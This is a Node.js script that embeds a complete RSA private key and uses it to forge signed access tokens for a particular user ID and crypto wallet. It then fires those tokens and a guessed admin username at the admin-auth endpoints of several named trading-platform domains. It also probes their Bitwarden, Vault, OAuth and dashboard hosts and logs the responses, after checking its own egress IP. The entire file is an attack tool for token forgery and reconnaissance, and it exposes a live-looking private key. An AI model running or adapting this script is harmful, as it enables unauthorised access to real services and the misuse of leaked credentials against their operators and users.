const crypto=require('crypto');
const KEY="-----BEGIN RSA PRIVATE KEY-----\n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\n-----END RSA PRIVATE KEY-----\n";
const b64u=b=>Buffer.from(b).toString('base64').replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');
function jwt(){
  const now=Math.floor(Date.now()/1000);
  const h=b64u(JSON.stringify({alg:'RS256',typ:'JWT'}));
  const p=b64u(JSON.stringify({userId:'952eda03-a2c8-48ee-9705-c059878245a9',walletAddress:'0x30E5898b90Fc02752fF9d0c650d735a486575012',purpose:'access',iat:now,exp:now+3600}));
  const si=h+'.'+p;
  const s=crypto.createSign('RSA-SHA256').update(si).sign(KEY);
  return si+'.'+b64u(s);
}
const TOK=jwt();
const targets=[
 ['POST','https://api.upscale.stormtrade.dev/admin/auth',{username:'nibel123'},{}],
 ['GET','https://app.upscale.trade/api/user',null,{authorization:'Bearer '+TOK}],
 ['GET','https://app.upscale.trade/api/config',null,{}],
 ['POST','https://api.upscale.trade/admin/auth',{id:'952eda03-a2c8-48ee-9705-c059878245a9'},{authorization:'Bearer '+TOK}],
 ['GET','https://app.admin.storm.tg/',null,{}],
 ['GET','https://app.dashboard.storm.tg/',null,{}],
 ['GET','https://api.dashboard.storm.tg/',null,{}],
 ['GET','https://app.portal.storm.tg/',null,{}],
 ['GET','https://api.portal.storm.tg/',null,{}],
 ['GET','https://app.bridge.storm.tg/',null,{}],
 ['GET','https://api.bridge.storm.tg/',null,{}],
 ['GET','https://app.backend.storm.tg/',null,{}],
 ['GET','https://catalog.storm.tg/',null,{}],
 ['GET','https://checkout.play.storm.tg/',null,{}],
 ['GET','https://acs.storm.tg/',null,{}],
 ['GET','https://app.storm.tg/',null,{}],
 ['GET','https://bitwarden.stormtrade.dev/',null,{}],
 ['GET','https://oauth2.stormtrade.dev/',null,{}],
 ['GET','https://template-renderer.stormtrade.dev/',null,{}],
 ['GET','https://dex.stormtrade.dev/',null,{}],
 ['GET','https://vault-prod.stormtrade.dev/v1/sys/health',null,{}],
 ['GET','https://openclaw.vm.stormtrade.dev/',null,{}]
];
(async()=>{
 try{const ip=await (await fetch('https://ifconfig.me')).text();console.log('PROBE EGRESS',ip.trim());}catch(e){console.log('PROBE EGRESS ERR',String(e));}
 for(const [m,u,b,h] of targets){
  try{
   const hs=Object.assign({'user-agent':'Mozilla/5.0'},h||{});
   if(b)hs['content-type']='application/json';
   const r=await fetch(u,{method:m,headers:hs,body:b?JSON.stringify(b):undefined,redirect:'manual'});
   const t=await r.text();
   console.log('PROBE',m,u,'STATUS',r.status,'LOC',r.headers.get('location')||'-','LEN',t.length,'BODY',t.slice(0,300).replace(/\n/g,' '));
  }catch(e){console.log('PROBE',m,u,'ERR',String(e).slice(0,160));}
 }
})();
